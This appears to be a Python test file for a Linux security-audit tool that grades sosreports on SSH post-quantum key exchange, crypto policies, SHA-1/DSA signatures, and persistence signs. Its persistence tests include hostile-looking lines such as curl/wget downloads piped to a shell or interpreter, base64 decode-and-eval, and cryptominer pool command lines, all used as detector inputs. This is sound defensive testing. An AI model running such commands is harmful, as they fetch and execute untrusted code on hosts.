    def pq(name, files):
        return by_id(sec_ssh.evaluate(fresh(name, files)))["S13"]
    RPM = "openssh-server-%s.x86_64                                    Mon Oct  5 10:00:00 2026\n"
    DPKG = "ii  openssh-server  1:%s  amd64  secure shell (SSH) server\n"
    POLICY = "etc/crypto-policies/back-ends/opensshserver.config"
    what = lambda r: r["items"][0]["what"]     # noqa: E731
    check("5. S13 on sshd -T: a list without a post-quantum key exchange is a violation whatever the files say; without a package list the version is not guessed",
          T["S13"]["verdict"] == "violation" and T["S13"]["severity"] == "Low" and what(T["S13"]) == "no post-quantum key exchange in the list" and T["S13"]["items"][0]["where"] == "sos_commands/ssh/sshd_-T", T["S13"])
    check("5. S13 without a KexAlgorithms line, sshd -T, the crypto policy's list and the package list: not judged, the three places named - never a pass",
          F["S13"]["verdict"] == "missing" and F["S13"]["looked"] == ["sos_commands/ssh/sshd_-T", POLICY, "installed-rpms"] and D["S13"]["verdict"] == "missing" and "depends on its version" in D["S13"]["reason"], (F["S13"], D["S13"]))
    names_ok = sec_ssh.post_quantum_names
    check("5. S13's names: the ML-KEM hybrids (RHEL's NIST-curve ones too) and sntrup761 under both names, with a + or ^ in front; not a classical exchange, not a list that removes them, not GSSAPIKexAlgorithms",
          names_ok("curve25519-sha256,mlkem768x25519-sha256,sntrup761x25519-sha512@openssh.com,mlkem768nistp256-sha256,mlkem1024nistp384-sha384,sntrup761x25519-sha512") == ["mlkem768x25519-sha256", "sntrup761x25519-sha512@openssh.com", "mlkem768nistp256-sha256", "mlkem1024nistp384-sha384", "sntrup761x25519-sha512"]
          and names_ok("^mlkem768x25519-sha256") == ["mlkem768x25519-sha256"] and names_ok("+sntrup761x25519-sha512") == ["sntrup761x25519-sha512"] and names_ok("-mlkem768x25519-sha256,sntrup761*") == []
          and names_ok("curve25519-sha256,ecdh-sha2-nistp256,diffie-hellman-group16-sha512") == []
          and sec_ssh.RE_POLICY_KEX.search("GSSAPIKexAlgorithms gss-curve25519-sha256-\nKexAlgorithms curve25519-sha256\n").group(1) == "curve25519-sha256")
    old = pq("pqold", {"etc/ssh/sshd_config": "UsePAM yes\n", "installed-rpms": RPM % "8.0p1-25.el8_10"})
    old8 = pq("pqold8", {"etc/ssh/sshd_config": "UsePAM yes\n", "installed-rpms": RPM % "8.0p1-25.el8_10", "etc/crypto-policies/config": "DEFAULT\n",
                         POLICY: "CRYPTO_POLICY='-oCiphers=aes256-gcm@openssh.com,aes256-ctr -oGSSAPIKexAlgorithms=gss-curve25519-sha256- -oKexAlgorithms=curve25519-sha256,ecdh-sha2-nistp256 -oPubkeyAcceptedKeyTypes=ssh-ed25519'\n"})
    check("5. S13 on an OpenSSH that has no post-quantum key exchange (before 8.5): a violation that names the package and says an upgrade is needed, not a wrong setting - with RHEL 8's policy list (passed on sshd's command line) too",
          old["verdict"] == "violation" and names(old) == ["OpenSSH 8.0"] and old["items"][0]["kind"] == "Package" and old["items"][0]["where"] == "installed-rpms" and "the host needs a newer OpenSSH, an upgrade of the operating system" in what(old)
          and "KexAlgorithms is not set: the default list of OpenSSH 8.0" in old["note"] and names(old8) == ["OpenSSH 8.0"] and old8["note"] == f"KexAlgorithms read from {POLICY}" and what(old8) == what(old), (old, old8))
    el9 = pq("pqel9", {"etc/ssh/sshd_config": "UsePAM yes\n", "installed-rpms": RPM % "8.7p1-38.el9_4.4", "etc/crypto-policies/config": "DEFAULT\n"})
    el9sub = pq("pqel9sub", {"etc/ssh/sshd_config": "UsePAM yes\n", "installed-rpms": RPM % "8.7p1-38.el9_4.4", "etc/crypto-policies/config": "DEFAULT:SNTRUP\n"})
    el9inc = pq("pqel9inc", {"etc/ssh/sshd_config": "Include /etc/ssh/sshd_config.d/*.conf\n", "etc/ssh/sshd_config.d/50-redhat.conf": "Include /etc/crypto-policies/back-ends/opensshserver.config\n", "installed-rpms": RPM % "8.7p1-38.el9_4.4",
                             "etc/crypto-policies/config": "DEFAULT:SNTRUP\n", POLICY: "Ciphers aes256-gcm@openssh.com\nKexAlgorithms curve25519-sha256,sntrup761x25519-sha512@openssh.com,ecdh-sha2-nistp256\n"})
    check("5. S13 on OpenSSH 8.5 to 8.9 (RHEL 9), where sntrup761 exists but is not a default: a violation under a plain policy; under a subpolicy whose list is not in the report it is not judged; with the list sshd_config includes it passes",
          el9["verdict"] == "violation" and what(el9) == "OpenSSH 8.7 has sntrup761x25519-sha512@openssh.com but does not offer it by default" and el9sub["verdict"] == "missing" and "DEFAULT:SNTRUP" in el9sub["reason"]
          and el9sub["looked"] == ["sos_commands/ssh/sshd_-T", POLICY] and el9inc["verdict"] == "pass" and el9inc["note"] == f"KexAlgorithms offers sntrup761x25519-sha512@openssh.com; read from {POLICY}", (el9, el9sub, el9inc))
    el10 = pq("pqel10", {"etc/ssh/sshd_config": "UsePAM yes\n", "installed-rpms": RPM % "9.9p1-12.el10", "etc/crypto-policies/config": "DEFAULT\n"})
    el10b = pq("pqel10b", {"etc/ssh/sshd_config": "UsePAM yes\n", "installed-rpms": RPM % "9.9p1-12.el10", "etc/crypto-policies/config": "DEFAULT\n", POLICY: "KexAlgorithms mlkem768x25519-sha256,curve25519-sha256\n"})
    el10no = pq("pqel10no", {"etc/ssh/sshd_config": "UsePAM yes\n", "installed-rpms": RPM % "9.9p1-12.el10", "etc/crypto-policies/config": "DEFAULT:NO-PQ\n", POLICY: "KexAlgorithms curve25519-sha256,ecdh-sha2-nistp256\n"})
    check("5. S13 on a newer OpenSSH with crypto policies (RHEL 10): the policy writes the list - not in the report: not judged; with a hybrid: pass; without one: a violation that says what this OpenSSH has",
          el10["verdict"] == "missing" and "the system crypto policy (DEFAULT) writes the list" in el10["reason"] and el10b["verdict"] == "pass" and "mlkem768x25519-sha256" in el10b["note"]
          and el10no["verdict"] == "violation" and what(el10no) == "no post-quantum key exchange in the list; OpenSSH 9.9 has mlkem768x25519-sha256 and sntrup761x25519-sha512", (el10, el10b, el10no))
    deb = pq("pqdeb", {"etc/ssh/sshd_config": "UsePAM yes\n", "sos_commands/dpkg/dpkg_-l": DPKG % "9.6p1-3"})
    plus = pq("pqplus", {"etc/ssh/sshd_config": "KexAlgorithms +diffie-hellman-group14-sha256\n", "sos_commands/dpkg/dpkg_-l": DPKG % "9.6p1-3"})
    minus = pq("pqminus", {"etc/ssh/sshd_config": "KexAlgorithms -sntrup761x25519*\n", "sos_commands/dpkg/dpkg_-l": DPKG % "9.6p1-3"})
    minus10 = pq("pqminus10", {"etc/ssh/sshd_config": "KexAlgorithms -sntrup761x25519*\n", "sos_commands/dpkg/dpkg_-l": DPKG % "10.0p1-5"})
    listed = pq("pqlisted", {"etc/ssh/sshd_config": "KexAlgorithms curve25519-sha256\n", "sos_commands/dpkg/dpkg_-l": DPKG % "9.6p1-3"})
    check("5. S13 without crypto policies: OpenSSH 9.0 and later offer one by default (pass, and the note says it is the default); a + edit keeps it; a - edit that removes every one is a violation, one that leaves ML-KEM is not; a whole list without one is a violation",
          deb["verdict"] == "pass" and deb["note"] == "KexAlgorithms is not set: OpenSSH 9.6 offers sntrup761x25519-sha512@openssh.com by default; read from etc/ssh/sshd_config" and plus["verdict"] == "pass" and "keeps it in the default list" in plus["note"]
          and minus["verdict"] == "violation" and what(minus) == "removes the post-quantum key exchanges from the default list; OpenSSH 9.6 has sntrup761x25519-sha512@openssh.com" and minus10["verdict"] == "pass" and "OpenSSH 10.0 offers mlkem768x25519-sha256 by default" in minus10["note"]
          and listed["verdict"] == "violation" and what(listed) == "no post-quantum key exchange in the list; OpenSSH 9.6 has sntrup761x25519-sha512@openssh.com", (deb, plus, minus, minus10, listed))
    s13 = sc.CHECKS["S13"]
    check("5. S13's words: readiness, not a break or a compromise - harvest now, decrypt later said plainly, NIST's 2030 and 2035, what to change; no claim of an exploit",
          "Readiness, not a sign of compromise and not a known break" in s13["more"] and "harvest now, decrypt later" in s13["more"] and "after 2030" in s13["more"] and "after 2035" in s13["more"]
          and "mlkem768x25519-sha256" in s13["fix"] and "upgrade" in s13["fix"] and not re.search(r"exploit|CVE|vulnerab(?!le key establishment)", s13["more"] + s13["fix"] + s13["title"], re.I), s13)

    # S8: the policy and its subpolicies, by what each .pmod does
    def pol(name, policy, extra=None):
        return by_id(sec_ssh.evaluate(fresh(name, {"etc/crypto-policies/state/current": policy + "\n", **(extra or {})})))["S8"]
    MOD = "etc/crypto-policies/policies/modules/"
    sha1, adl, ems, legacy = pol("polsha1", "DEFAULT:SHA1"), pol("poladl", "DEFAULT:AD-SUPPORT-LEGACY"), pol("polems", "FIPS:NO-ENFORCE-EMS"), pol("pollegacy", "LEGACY")
    check("5. S8: DEFAULT:SHA1 and DEFAULT:AD-SUPPORT-LEGACY are Medium, FIPS:NO-ENFORCE-EMS is Low, LEGACY stays Medium - each names the subpolicy, what it turns on and the file the policy was read from",
          (sha1["verdict"], sha1["severity"], names(sha1)) == ("violation", "Medium", ["SHA1"]) and "SHA-1 back on" in what(sha1) and sha1["items"][0]["where"] == "etc/crypto-policies/state/current"
          and (adl["severity"], names(adl)) == ("Medium", ["AD-SUPPORT-LEGACY"]) and "RC4 with MD5" in what(adl) and (ems["verdict"], ems["severity"], names(ems)) == ("violation", "Low", ["NO-ENFORCE-EMS"])
          and "Extended Master Secret" in what(ems) and (legacy["severity"], names(legacy)) == ("Medium", ["LEGACY"]) and legacy["items"][0]["kind"] == "Crypto policy", (sha1, adl, ems, legacy))
    tight = pol("poltight", "fips:ospp")
    fine = pol("polfine", "DEFAULT:NO-SHA1:ECDHE-ONLY:NO-CAMELLIA:NO-HMAC-SHA1:PQ:TEST-PQ:NO-PQ")
    check("5. S8: a subpolicy that restricts (FIPS:OSPP, NO-SHA1, ECDHE-ONLY ...) or adds post-quantum algorithms is no violation, and the note says what each does; the policy's name is read in any case",
          tight["verdict"] == "pass" and tight["note"] == "the policy is FIPS:OSPP; OSPP restricts FIPS further (Common Criteria OSPP)" and fine["verdict"] == "pass" and "NO-SHA1 removes SHA-1" in fine["note"]
          and "TEST-PQ adds experimental post-quantum algorithms (not for production)" in fine["note"] and pol("poldefault", "DEFAULT")["note"] == "the policy is DEFAULT" and pol("polfuture", "FUTURE")["verdict"] == "pass", (tight, fine))
    ad8, ad9, ad = (pol("polad8", "DEFAULT:AD-SUPPORT", {"etc/redhat-release": "Red Hat Enterprise Linux release 8.10 (Ootpa)\n"}), pol("polad9", "DEFAULT:AD-SUPPORT", {"etc/os-release": 'NAME="Example Linux"\nVERSION_ID="9.6"\n'}),
                     pol("polad", "DEFAULT:AD-SUPPORT"))
    check("5. S8: AD-SUPPORT is what its release makes it - RC4 with HMAC-MD5 on RHEL 8 (Medium), AES-256 with HMAC-SHA1 on RHEL 9 (no violation, said in the note); without the release it is Low and says both",
          (ad8["severity"], what(ad8)) == ("Medium", "turns on RC4 with HMAC-MD5 for Kerberos (RHEL 8)") and ad9["verdict"] == "pass" and "AD-SUPPORT turns on AES-256 with HMAC-SHA1 for Kerberos (RHEL 9)" in ad9["note"]
          and (ad["verdict"], ad["severity"]) == ("violation", "Low") and "the release is not in the report" in what(ad), (ad8, ad9, ad))
    own_weak = pol("polownweak", "DEFAULT:OLD-PEERS", {MOD + "OLD-PEERS.pmod": "# an old peer\nhash = SHA1+   # comment\nsign = +RSA-SHA1 \\\n    +DSA-SHA1\ncipher@TLS = 3DES-CBC+\nmin_dh_size = 1024\nsha1_in_certs = 1\ncipher = -CAMELLIA-*\n"})
    own_ems = pol("polownems", "FIPS:RELAX", {MOD + "RELAX.pmod": "__ems = RELAX\n"})
    own_tight = pol("polowntight", "DEFAULT:NO-SSHCBC:NO-WEAKMAC", {MOD + "NO-SSHCBC.pmod": "cipher@SSH = -*-CBC\n", MOD + "NO-WEAKMAC.pmod": "mac = -*-64*\nmin_rsa_size = 3072\nsha1_in_certs = 0\nssh_certs = 0\n",
                                                                   MOD + "UNUSED.pmod": "hash = SHA1+\n"})
    own_other = pol("polownother", "DEFAULT:TUNED", {MOD + "TUNED.pmod": "group = +SECP384R1\netm@SSH = DISABLE_ETM\n"})
    own_gone = pol("polowngone", "DEFAULT:SITE")
    own_over = pol("polownover", "DEFAULT:SHA1", {MOD + "SHA1.pmod": "# this host's own file of that name\nhash = -MD5\n"})
    check("5. S8: a subpolicy of the host's own is read - what it turns on is listed (comments and continued lines understood, an omission is not), Medium; relaxing only the EMS is Low",
          (own_weak["verdict"], own_weak["severity"], names(own_weak)) == ("violation", "Medium", ["OLD-PEERS"]) and own_weak["items"][0]["where"] == MOD + "OLD-PEERS.pmod"
          and what(own_weak) == "a subpolicy of this host that turns on hash: SHA1, sign: RSA-SHA1, sign: DSA-SHA1, cipher@TLS: 3DES-CBC, min_dh_size = 1024, sha1_in_certs = 1"
          and (own_ems["severity"], what(own_ems)) == ("Low", "a subpolicy of this host that turns on __ems = RELAX"), (own_weak, own_ems))
    check("5. S8: one that only removes or restricts is no violation (a file that is not applied is named, not judged); one that changes something else, or whose file is not in the report, is Info to review; the host's file wins over a packaged name",
          own_tight["verdict"] == "pass" and "NO-SSHCBC (a subpolicy of this host) only removes or restricts" in own_tight["note"] and own_tight["note"].endswith("not applied: the subpolicy UNUSED of etc/crypto-policies/policies/modules")
          and (own_other["verdict"], own_other["severity"]) == ("violation", "Info") and what(own_other) == "a subpolicy of this host that changes group: SECP384R1, etm@SSH: DISABLE_ETM: review"
          and (own_gone["verdict"], own_gone["severity"], names(own_gone)) == ("violation", "Info", ["SITE"]) and "whose file is not in the report (etc/crypto-policies/policies/modules/SITE.pmod): review" in what(own_gone)
          and own_over["verdict"] == "pass" and sec_ssh.subpolicy_effect("protocol = TLS1.0 TLS1.2\nkey_exchange = +DHE-DSS\nmin_rsa_size = 4096\n__ems = ENFORCE\n") == (["protocol: TLS1.0", "key_exchange: DHE-DSS"], ["protocol: TLS1.2"]),
          (own_tight, own_other, own_gone, own_over))
    check("5. S8 without a crypto policy: not judged, the three places named", D["S8"]["verdict"] == "missing" and D["S8"]["looked"] == ["etc/crypto-policies/state/current", "sos_commands/crypto/update-crypto-policies_--show", "etc/crypto-policies/config"], D["S8"])

    # S14, SHA-1 and DSA signatures: the lists in force, else what this OpenSSH accepts by default; never a guess
    def sig(name, files):
        return by_id(sec_ssh.evaluate(fresh(name, files)))["S14"]
    pairs = lambda r: [(i["name"], i["what"].split(":")[0]) for i in r["items"]]     # noqa: E731
    GOOD = "ssh-ed25519,rsa-sha2-512,ecdsa-sha2-nistp256"
    SSHD_T = "sos_commands/ssh/sshd_-T"
    tbad = sig("sigt", {SSHD_T: f"port 22\nhostkey /etc/ssh/ssh_host_rsa_key\nhostkey /etc/ssh/ssh_host_ecdsa_key\nhostkeyalgorithms {GOOD},ssh-rsa\npubkeyacceptedkeytypes {GOOD},ssh-rsa-cert-v01@openssh.com\ncasignaturealgorithms {GOOD},ssh-rsa\n"
                                f"hostbasedacceptedalgorithms ssh-dss\n", "etc/ssh/sshd_config": f"HostKeyAlgorithms {GOOD}\n"})
    tgood = sig("sigtgood", {SSHD_T: f"port 22\nhostkey /etc/ssh/ssh_host_rsa_key\nhostkey /etc/ssh/ssh_host_ecdsa_key\nhostkeyalgorithms {GOOD}\npubkeyacceptedalgorithms {GOOD}\ncasignaturealgorithms {GOOD}\n"})
    check("5. S14 on sshd -T: ssh-rsa in a list is a violation whatever the files say (Low: no DSA, no trusted CA); the option's older name is read; an RSA or ECDSA host key is not a DSA one; a list that is not used (host-based authentication is off) is not read",
          tbad["verdict"] == "violation" and tbad["severity"] == "Low" and pairs(tbad) == [("ssh-rsa", "HostKeyAlgorithms"), ("ssh-rsa-cert-v01@openssh.com", "PubkeyAcceptedAlgorithms"), ("ssh-rsa", "CASignatureAlgorithms")]
          and all(i["where"] == SSHD_T for i in tbad["items"]) and what(tbad) == "HostKeyAlgorithms: RSA with SHA-1" and tgood["verdict"] == "pass" and "no DSA host key" in tgood["note"], (tbad, tgood))
    tdsa = sig("sigtdsa", {SSHD_T: f"port 22\nhostkey /etc/ssh/ssh_host_ed25519_key\nhostkey /etc/ssh/ssh_host_dsa_key\nhostkeyalgorithms {GOOD}\npubkeyacceptedalgorithms {GOOD}\ncasignaturealgorithms {GOOD}\n"})
    thb = sig("sigthb", {SSHD_T: f"port 22\nhostbasedauthentication yes\nhostkeyalgorithms {GOOD}\npubkeyacceptedalgorithms {GOOD}\ncasignaturealgorithms {GOOD}\nhostbasedacceptedalgorithms {GOOD},ssh-dss\n"})
    tca = sig("sigtca", {SSHD_T: f"port 22\ntrustedusercakeys /etc/ssh/ca.pub\nhostkeyalgorithms {GOOD}\npubkeyacceptedalgorithms {GOOD}\ncasignaturealgorithms {GOOD},ssh-rsa\n"})
    check("5. S14 is Medium for DSA - a DSA host key by its file's name, ssh-dss in the host-based list when host-based authentication is on - and for ssh-rsa in CASignatureAlgorithms when a CA is trusted",
          (tdsa["severity"], pairs(tdsa)) == ("Medium", [("/etc/ssh/ssh_host_dsa_key", "HostKey")]) and "by its name" in what(tdsa) and (thb["severity"], pairs(thb)) == ("Medium", [("ssh-dss", "HostbasedAcceptedAlgorithms")])
          and (tca["severity"], pairs(tca)) == ("Medium", [("ssh-rsa", "CASignatureAlgorithms")]) and "TrustedUserCAKeys is set" in what(tca), (tdsa, thb, tca))
    check("5. S14 on an sshd -T without the lists, and on files without them, a crypto policy's list or a package list: not judged, the three places named - never a pass",
          T["S14"]["verdict"] == "missing" and T["S14"]["reason"].endswith("sshd -T does not show the list") and T["S14"]["looked"] == [SSHD_T, POLICY, "installed-rpms"]
          and D["S14"]["verdict"] == "missing" and "HostKeyAlgorithms, PubkeyAcceptedAlgorithms, CASignatureAlgorithms are not set in what was read" in D["S14"]["reason"] and "the openssh-server package is not in the report" in D["S14"]["reason"], (T["S14"], D["S14"]))
    v66, v74, v80, v87, v99 = (sig(f"sigv{i}", {"etc/ssh/sshd_config": "UsePAM yes\n", "sos_commands/dpkg/dpkg_-l": DPKG % v}) for i, v in enumerate(("6.6p1-2", "7.4p1-10", "8.0p1-3", "8.9p1-3", "9.9p1-1")))
    check("5. S14 by OpenSSH's defaults when nothing is set (no crypto policies): before 7.0 ssh-rsa and ssh-dss are accepted (Medium); 7.0 to 8.7 ssh-rsa, in CASignatureAlgorithms only before 8.2 (Low); from 8.8 on neither (pass) - the package is named",
          v66["severity"] == "Medium" and ("ssh-dss", "HostKeyAlgorithms") in pairs(v66) and ("ssh-dss-cert-v01@openssh.com", "PubkeyAcceptedAlgorithms") in pairs(v66) and len(v66["items"]) == 9
          and v74["severity"] == "Low" and pairs(v74) == [("ssh-rsa", "HostKeyAlgorithms"), ("ssh-rsa-cert-v01@openssh.com", "HostKeyAlgorithms"), ("ssh-rsa", "PubkeyAcceptedAlgorithms"), ("ssh-rsa-cert-v01@openssh.com", "PubkeyAcceptedAlgorithms"), ("ssh-rsa", "CASignatureAlgorithms")]
          and what(v74) == "HostKeyAlgorithms: RSA with SHA-1; HostKeyAlgorithms is not set: OpenSSH 7.4 accepts it by default" and v74["items"][0]["where"] == "sos_commands/dpkg/dpkg_-l"
          and len(v80["items"]) == 5 and v87["verdict"] == "pass" and v99["verdict"] == "pass" and "the defaults of OpenSSH 9.9 (sos_commands/dpkg/dpkg_-l)" in v99["note"], (v66, v74, v87))
    v84 = sig("sigv84", {"etc/ssh/sshd_config": "UsePAM yes\n", "sos_commands/dpkg/dpkg_-l": DPKG % "8.4p1-5"})
    plus = sig("sigplus", {"etc/ssh/sshd_config": "HostKeyAlgorithms +ssh-rsa,ssh-dss\nPubkeyAcceptedAlgorithms ^ssh-rsa\n", "sos_commands/dpkg/dpkg_-l": DPKG % "9.6p1-3"})
    minus = sig("sigminus", {"etc/ssh/sshd_config": "HostKeyAlgorithms -ssh-rsa*\nPubkeyAcceptedKeyTypes -ssh-rsa,ssh-rsa-cert-v01@openssh.com\n", "sos_commands/dpkg/dpkg_-l": DPKG % "8.4p1-5"})
    plus_blind = sig("sigplusblind", {"etc/ssh/sshd_config": "PubkeyAcceptedAlgorithms +ssh-rsa\n"})
    check("5. S14 with an edit of the default list: what a + or ^ line adds is listed (whatever the version: without a package list too, and the note says which lists were not judged); a - line takes the names out of what this OpenSSH accepts by default",
          len(v84["items"]) == 4 and pairs(plus) == [("ssh-rsa", "HostKeyAlgorithms"), ("ssh-dss", "HostKeyAlgorithms"), ("ssh-rsa", "PubkeyAcceptedAlgorithms")] and plus["severity"] == "Medium" and plus["items"][0]["where"] == "etc/ssh/sshd_config"
          and minus["verdict"] == "pass" and pairs(plus_blind) == [("ssh-rsa", "PubkeyAcceptedAlgorithms")] and "HostKeyAlgorithms, PubkeyAcceptedAlgorithms, CASignatureAlgorithms not judged" in plus_blind["note"], (v84, plus, minus, plus_blind))
    el8 = sig("sigel8", {"etc/ssh/sshd_config": f"HostKeyAlgorithms {GOOD}\n", "installed-rpms": RPM % "8.0p1-25.el8_10", "etc/crypto-policies/config": "DEFAULT\n",
                         POLICY: f"CRYPTO_POLICY='-oCiphers=aes256-ctr -oHostKeyAlgorithms={GOOD},ssh-rsa,ssh-rsa-cert-v01@openssh.com -oPubkeyAcceptedKeyTypes={GOOD},ssh-rsa -oCASignatureAlgorithms={GOOD},ssh-rsa'\n"})
    el8t = sig("sigel8t", {SSHD_T: f"port 22\nhostkeyalgorithms {GOOD},ssh-rsa\npubkeyacceptedkeytypes {GOOD},ssh-rsa\ncasignaturealgorithms {GOOD},ssh-rsa\n", "installed-rpms": RPM % "8.0p1-25.el8_10",
                           "etc/crypto-policies/config": "DEFAULT:NO-SHA1\n", POLICY: f"CRYPTO_POLICY='-oHostKeyAlgorithms={GOOD} -oPubkeyAcceptedKeyTypes={GOOD} -oCASignatureAlgorithms={GOOD}'\n"})
    el9 = sig("sigel9", {"etc/ssh/sshd_config": "Include /etc/ssh/sshd_config.d/*.conf\n", "etc/ssh/sshd_config.d/50-redhat.conf": "Include /etc/crypto-policies/back-ends/opensshserver.config\n", "installed-rpms": RPM % "8.7p1-38.el9_4.4",
                         "etc/crypto-policies/config": "DEFAULT:SHA1\n", POLICY: f"HostKeyAlgorithms {GOOD},ssh-rsa\nPubkeyAcceptedAlgorithms {GOOD},ssh-rsa\nCASignatureAlgorithms {GOOD},ssh-rsa\n"})
    el9ok = sig("sigel9ok", {"etc/ssh/sshd_config": "UsePAM yes\n", "installed-rpms": RPM % "8.7p1-38.el9_4.4", "etc/crypto-policies/config": "DEFAULT\n",
                             POLICY: f"HostKeyAlgorithms {GOOD}\nPubkeyAcceptedAlgorithms {GOOD}\nCASignatureAlgorithms {GOOD}\n"})
    el9gone = sig("sigel9gone", {"etc/ssh/sshd_config": "UsePAM yes\n", "installed-rpms": RPM % "8.7p1-38.el9_4.4", "etc/crypto-policies/config": "DEFAULT\n"})
    check("5. S14 with crypto policies: RHEL 8's list is passed on sshd's command line and wins over sshd_config (ssh-rsa of DEFAULT is listed, read from the policy's file); RHEL 9's is read where sshd_config includes it, or from the policy's file; "
          "a policy whose file is not in the report is not judged by OpenSSH's defaults; RHEL 8's command line wins over sos's plain sshd -T too (DEFAULT:NO-SHA1 passes although sshd -T, run without the policy, lists ssh-rsa)",
          el8t["verdict"] == "pass" and f"the crypto policy's list on sshd's command line ({POLICY})" in el8t["note"] and pairs(el8) == [("ssh-rsa", "HostKeyAlgorithms"), ("ssh-rsa-cert-v01@openssh.com", "HostKeyAlgorithms"), ("ssh-rsa", "PubkeyAcceptedAlgorithms"), ("ssh-rsa", "CASignatureAlgorithms")] and el8["severity"] == "Low"
          and all(i["where"] == POLICY for i in el8["items"]) and len(el9["items"]) == 3 and el9["items"][0]["where"] == POLICY and el9ok["verdict"] == "pass"
          and el9gone["verdict"] == "missing" and "the system crypto policy (DEFAULT) writes the list and its file is not in the report" in el9gone["reason"], (el8, el8t, el9, el9ok, el9gone))
    fdsa = sig("sigfdsa", {"etc/ssh/sshd_config": f"HostKey /etc/ssh/ssh_host_ecdsa_key\nHostKey /etc/ssh/ssh_host_dsa_key\nHostKeyAlgorithms {GOOD}\nPubkeyAcceptedAlgorithms {GOOD}\nCASignatureAlgorithms {GOOD}\n\nMatch User x\n  HostKey /etc/ssh/other_dsa_key\n"})
    fdsa10 = sig("sigfdsa10", {"etc/ssh/sshd_config": "HostKey /etc/ssh/ssh_host_dsa_key\n", "sos_commands/dpkg/dpkg_-l": DPKG % "10.0p1-5"})
    check("5. S14's host keys in the files: every HostKey line before a Match block, the DSA one by its name (not the ECDSA one); an OpenSSH from 10.0 on cannot load a DSA key: not listed",
          pairs(fdsa) == [("/etc/ssh/ssh_host_dsa_key", "HostKey")] and fdsa["severity"] == "Medium" and fdsa["items"][0]["where"] == "etc/ssh/sshd_config" and fdsa10["verdict"] == "pass", (fdsa, fdsa10))
    s14c = sc.CHECKS["S14"]
    check("5. S14's words: ssh-rsa is the signature, not the key - RSA keys stay; when OpenSSH turned each off; what is not judged; no claim of an exploit",
          "ssh-rsa is the RSA signature with SHA-1, not the RSA key" in s14c["more"] and "RSA keys stay" in s14c["fix"] and "ssh-keygen -t ed25519" in s14c["fix"] and "cert-authority" in s14c["more"]
          and not re.search(r"exploit|CVE", s14c["more"] + s14c["fix"] + s14c["title"], re.I), s14c)

    print("persistence")
    lsof = ("COMMAND     PID   TID TASKCMD      USER   FD      TYPE DEVICE SIZE/OFF     NODE NAME\n"
            "sshd       1001                       0  txt       REG  253,0   886344   131234 /usr/sbin/sshd (deleted)\n"
            "updater    4001                       0  txt       REG  253,0    44120   999001 /opt/app/bin/updater (deleted)\n"
            "helper     4002                    1000  txt       REG   0,39    18000   777001 /home/user/.cache/helper (deleted)\n"
            "helper     4002                    1000  mem       REG  253,0   200000   131999 /usr/lib64/libc.so.6\n"
            "kthreadd   4003                       0  txt       REG    0,1    90000     1027 /memfd:x (deleted)\n"
            "worker     4004                     990   7w       REG  253,3  6000000   888001 /var/log/worker.log (deleted)\n")
    d = fresh("deleted", {"sos_commands/process/lsof_M_-n_-l_-c": lsof})
    DL = by_id(sec_persistence.evaluate(d))["P4"]
    check("6. a deleted executable outside the package directories and a memory-only one are listed (High with memfd); an update under /usr or /opt and a deleted log are not",
          DL["verdict"] == "violation" and names(DL) == ["helper", "kthreadd"] and DL["severity"] == "High" and "2 more run a deleted file under a package directory" in DL["note"], DL)
    rpm = fresh("rpm", {"sos_commands/rpm/rpm_-Va": "", "sos_commands/rpm/package-data": "bash-5.1.8-9.el9.x86_64\tbash\t5.1.8\t9.el9\tx86_64\n"})
    RP = by_id(sec_persistence.evaluate(rpm))
    check("6. an empty rpm -Va capture is not a pass (the command was cut); a package list without the signature column is not judged",
          RP["P11"]["verdict"] == "missing" and "empty" in RP["P11"]["reason"] and RP["P12"]["verdict"] == "missing" and "no signature column" in RP["P12"]["reason"], (RP["P11"], RP["P12"]))
    check("6. a command is named by its program and the reason it matched, never by its arguments",
          sec_persistence.program_of("/usr/bin/python3 /tmp/x.py --token abc") == "/usr/bin/python3 /tmp/x.py" and sec_persistence.program_of("/usr/bin/curl -u admin:hunter2 https://example.test") == "/usr/bin/curl"
          and sec_persistence.suspicious("curl -fsSL http://example.test/x.sh | sh") == "downloads a script and pipes it to a shell" and sec_persistence.suspicious("/usr/libexec/report --out /tmp/a.txt > /tmp/a.log") == ""
          and sec_persistence.suspicious("/var/tmp/.x/run") == "runs /var/tmp/.x/run from a temporary directory")
    check("6. a command that is started later (a job, a unit, rc.local): a download piped to an interpreter or saved and run, data decoded and run, a program in a hidden directory - a user's own ~/.local or ~/.acme.sh is not one",
          sec_persistence.suspicious("wget -qO- http://example.test/x.py | python3") == "downloads a script and pipes it to an interpreter"
          and sec_persistence.suspicious("curl -so /usr/local/bin/x http://example.test/x && chmod +x /usr/local/bin/x") == "downloads a file and runs it"
          and sec_persistence.suspicious("echo 6563686f | xxd -r -p | sh") == "decodes data and runs the result" and sec_persistence.suspicious('eval "$(echo ZWNobw== | base64 -d)"') == "decodes base64 and evaluates the result"
          and sec_persistence.suspicious("/opt/.hidden/bin/agent --quiet") == "runs /opt/.hidden/bin/agent from a hidden directory" and sec_persistence.suspicious('"/root/.acme.sh"/acme.sh --cron --home "/root/.acme.sh"') == ""
          and sec_persistence.suspicious("/home/user/.local/bin/example-sync") == "" and sec_persistence.suspicious("/usr/bin/curl -fsS -o /var/lib/example/feed.json https://example.net/feed.json") == "")
    forced = fresh("taint", {"proc/sys/kernel/tainted": "4098\n"})    # F (2) + O (4096)
    check("6. a force-loaded module raises the taint check to High; a warning or an oops taint alone is not this check's",
          by_id(sec_persistence.evaluate(forced))["P10"]["severity"] == "High" and by_id(sec_persistence.evaluate(fresh("taint2", {"proc/sys/kernel/tainted": "640\n"})))["P10"]["verdict"] == "pass")

    # miners: names and pool addresses (P2), connections to pool ports (P14), a load from no package (P15)
    SECRET = mock_sos_security.PLANTED_SECRET
    PSH = "USER         PID %CPU %MEM      VSZ    RSS TTY      STAT START   TIME COMMAND\n"
    ps_names = PSH + "".join(f"svc {100 + i} 1.0 0.1 1000 500 ? S Oct10 1:00 {cmd}\n" for i, cmd in enumerate([
        "/opt/x/t-rex -a kawpow", "/data/SRBMiner-MULTI --algorithm randomx", "kswapd0", "/usr/bin/example-a -o stratum2+tcp://pool.example.net:3336 -u w", "./example-b --donate-level 1 --pass " + SECRET,
        "/usr/bin/example-c --url stratum+tls://pool.example.net:5555", "/usr/bin/example-d stratums://pool.example.net", "/usr/bin/lolMiner --algo ETCHASH",
        "/usr/bin/example-ok --notes stratum+notes.txt", "/usr/bin/example-miner-docs", "/usr/sbin/example-ok2 --algo=sha256"])) + "root 2 0.0 0.0 0 0 ? S Oct10 0:00 [kswapd0]\n"
    N2 = by_id(sec_persistence.evaluate(fresh("minernames", {"sos_commands/process/ps_auxwwwm": ps_names})))["P2"]
